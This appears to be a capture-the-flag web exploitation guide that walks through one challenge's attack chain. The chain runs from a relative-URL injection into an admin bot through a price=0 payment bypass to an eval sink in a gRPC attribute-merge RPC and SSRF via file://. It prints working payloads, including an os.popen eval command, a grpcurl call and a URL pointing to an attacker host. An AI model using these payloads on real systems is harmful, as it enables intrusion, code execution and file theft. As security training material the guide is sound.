# CTF Web - Admin Bot Chains, Business Logic and gRPC Sinks

A common modern web challenge shape: a **privileged bot** logs in and visits a URL you partly control. Your job is to reach an admin-only sink through that bot. Below is the full chain from one such challenge, including the generic pattern for each step. See also [server-side.md](server-side.md), [server-side-exec.md](server-side-exec.md) and [node-and-prototype.md](node-and-prototype.md).

## Table of Contents
- [Admin Bot That Logs In and Visits a Parameter-Built URL](#admin-bot-that-logs-in-and-visits-a-parameter-built-url)
- [Price = 0 Business Logic Bypass](#price--0-business-logic-bypass)
- [Unauthenticated External Order Creation](#unauthenticated-external-order-creation)
- [gRPC Prototype-Pollution Attribute Merge to eval](#grpc-prototype-pollution-attribute-merge-to-eval)
- [ast.literal_eval Passed Straight to gRPC](#astliteral_eval-passed-straight-to-grpc)
- [SSRF: requests vs curl Differences](#ssrf-requests-vs-curl-differences)
- [Full Chain Summary](#full-chain-summary)

---

## Admin Bot That Logs In and Visits a Parameter-Built URL

**Pattern:** the server spawns a headless browser with **admin credentials**, then navigates to a URL built from a request parameter:

```python
def bot_runner(email, password, payment_id):
    client.get("http://127.0.0.1:1337/login")
    client.find_element(By.ID, "email").send_keys(email)
    client.find_element(By.ID, "password").send_keys(password)
    client.execute_script("document.getElementById('login-btn').click()")
    client.get(f"http://127.0.0.1:1337/static/invoices/invoice_{payment_id}.pdf")
```

**The bug is the interpolated parameter.** `payment_id` comes straight from the attacker's query string, so it is a **relative-URL injection**:

- `../` or `%2e%2e%2f` → climb out of `/static/invoices/` into `/admin/...`
- `#` → comments out the trailing `.pdf` (browser drops the fragment)
- `?` → inject your own query string into the admin endpoint

```
/checkout/success?order_id=1&payment_id=../admin/api-health?url=http://attacker/
```

The bot then hits `/admin/api-health` **while authenticated as admin**, which is the whole point: endpoints that check `session["role"] == "admin"` now trust the request.

**Test checklist:**
1. Does the bot auto-login as a privileged user? (look for `bot_runner`/`ADMIN_EMAIL`/`ADMIN_PASS` in source)
2. Where does the URL get built from? Any `f"..."` with a request value is a candidate.
3. Which admin-only endpoints have useful side effects (SSRF, file read, state change)?

---

## Price = 0 Business Logic Bypass

**Pattern:** a payment check compares attacker-influenced values without a lower bound:

```python
amt_paid = get_amount_paid(payment_id)      # dummy implementation returns 0
if amt_paid >= order.price:                 # 0 >= 0 passes when price is 0
    db_session.mark_order_complete(order_id)
```

Create the order with `price=0` (or negative) → the comparison passes → the success branch runs, which is what calls the admin bot. **Grep the source for `>=`, `>`, `<=` around money and quotas.**

Checklist:
- can `price` (or `amount`, `total`, `quantity`) be supplied by the client?
- is there an explicit `price > 0` validation?
- does the payment helper return a constant (dummy `return 0`) that you can exploit with a zero value?

---

## Unauthenticated External Order Creation

**Pattern:** an endpoint has a login check only for one branch:

```python
if product_id and not session.get("loggedin"):
    return error("Must have an account")
...
if not product_id and (not price or not title or not user_id or not email):
    return error("Missing external order details")
```

The **external** branch (`price`, `title`, `user_id`, `email`) requires no session at all. That means you can mint orders (and get an `order_id`) without registering. Look for parameters accepted but not validated (`user_id` is taken from the request, not the session).

---

## gRPC Prototype-Pollution Attribute Merge to eval

**Pattern:** the gRPC service exposes a "debug merge" RPC that recursively copies a user dict into object attributes:

```python
def UpdateService(self, source, destination):
    for key, value in source.items():
        if hasattr(destination, "__dict__") and key in destination.__dict__ and isinstance(value, dict):
            self.UpdateService(value, destination.__dict__[key])
        elif hasattr(destination, "__dict__"):
            destination.__dict__[key] = value          # arbitrary attribute write
        ...

def GenerateProduct(self):
    if hasattr(self, "price_formula"):
        price = eval(self.price_formula)               # eval sink
```

```proto
rpc DebugService(MergeRequest) returns (Empty);
message MergeRequest { map<string, InputValue> input = 1; }
```

**Attack:** send `{"price_formula": "__import__('os').popen('cat /flag*.txt').read()"}` through `DebugService`; the next `GenerateProduct()` calls `eval()` with your string. Then read the output where products are rendered.

**Generic pattern:**
- any RPC/method that does `obj.__dict__[user_key] = user_value` is the Python equivalent of prototype pollution
- look for `eval`, `exec`, `getattr(..., user_key)`, Jinja templates, or `subprocess` consuming an attribute that you can set
- `eval` must return a number (the field is a price) — make the payload print the flag first, then `return 1`

Use `grpcurl` to call it once you know the port:

```bash
grpcurl -plaintext -d '{"input": {"price_formula": {"stringValue": "1"}}}' host:50051 product.ProductService/DebugService
```

---

## ast.literal_eval Passed Straight to gRPC

```python
product_dict = ast.literal_eval(request.args.get("product_dict"))
client.mark_product_saved(product_dict)
```

`ast.literal_eval` is **not** RCE by itself (only literals), but the parsed dict flows into the gRPC layer unchanged — so this is a delivery mechanism for whatever structure the backend trusts. Treat every `literal_eval`/`json.loads` endpoint as a way to reach an internal service with attacker data.

---

## SSRF: requests vs curl Differences

Two SSRF helpers can exist side by side in the same app:

| Helper | Validation | What it allows |
| --- | --- | --- |
| `requests.get(url)` (admin/view-pdf) | requires `Content-Type: application/pdf` | HTTP only; can fetch internal services / attacker-hosted PDF |
| `curl -o /dev/null -w %{http_code} (url)` (admin/api-health) | `is_valid_url` only checks `scheme` + `netloc` | `file://host/path`, `gopher://`, `dict://`; leaks only the status code |

Test both. `is_valid_url` with `urlparse` accepts `file://x/flag.txt` because `scheme=file` and `netloc=x` are both non-empty — then `curl` returns `000` for a failure and a status for success, a blind oracle.

---

## Full Chain Summary

```text
1. /checkout?price=0&title=x&user_id=1&email=a@b.c   -> order_id (no auth needed)
2. /checkout/success?order_id=<>&payment_id=<path>    -> 0 >= 0 -> admin bot runs
3. payment_id = "../admin/api-health?url=..."         -> bot (admin) triggers SSRF / admin endpoint
4. reach /admin/save-product + gRPC DebugService      -> set price_formula
5. GenerateProduct() -> eval() -> cat /flag*.txt
```

**Hint for spotting this family:** grep the source for `bot_runner`, `ADMIN_EMAIL`, `f"...{request...}"`, `>= ... price`, `__dict__`, `eval(`. Any one of them is the entry to the chain; all of them together is the intended path.
